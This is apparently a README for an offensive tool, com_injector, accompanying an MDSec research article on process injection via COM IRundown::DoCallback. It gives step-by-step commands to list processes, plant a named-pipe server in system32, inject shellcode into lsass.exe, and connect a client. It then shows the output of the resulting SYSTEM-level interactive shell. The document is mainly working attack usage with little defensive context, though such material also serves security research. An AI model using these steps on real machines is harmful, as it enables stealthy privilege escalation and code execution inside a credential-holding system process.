# Process Injection via Component Object Model (COM) IRundown::DoCallback() for run cmd.exe from lsass.exe or other pids
![com_injector](example.png)
<br>
```
List Pids for inject:<br>
com_injector.exe -l<br>
lsass.exe pid 902<br>
<br>
copy pipe server to system path for easy and quick run in shellcode.<br>
copy cps.exe %SystemRoot%\system32\cps.exe<br>
Injection to lsass.exe pid 902 shellcode cps.bin will run %SystemRoot%\system32\cps.exe - it's pipe server for run cmd.exe<br>
com_injector.exe 902 -s c:\temp\cps.bin<br>
For SYSTEM ELEVATED process run cpc.exe - it's pipe client<br>
c:\temp\cpc.exe<br>
```
<br>
```
=== Secure Pipe Command Client ===<br>
[*] Connecting to named pipe...<br>
[+] Connected to named pipe<br>
[*] Receiving encryption keys...<br>
[*] Keys received successfully<br>
[+] Key exchange completed<br>
[+] Secure channel established<br>
<br>
=== Interactive Shell Started ===<br>
Type commands (Enter to execute)<br>
For KILL Pipe Server Type commmand: echo 1>%TEMP%\killpipenow<br>
Ctrl+C or type command exitpipenow to exit<br>
==================================<br>
<br>
[*] Starting receive loop<br>
Microsoft Windows [Version 10.0.26200.7623]<br>
(c) Корпорация Майкрософт (Microsoft Corporation). Все права защищены.<br>
<br>
C:\Users\alisa\source\repos\com_inject\x64\Release>><br>
```
<br>
<br>
<br>
Companion code to the following article:
https://www.mdsec.co.uk/2022/04/process-injection-via-component-object-model-com-irundowndocallback/
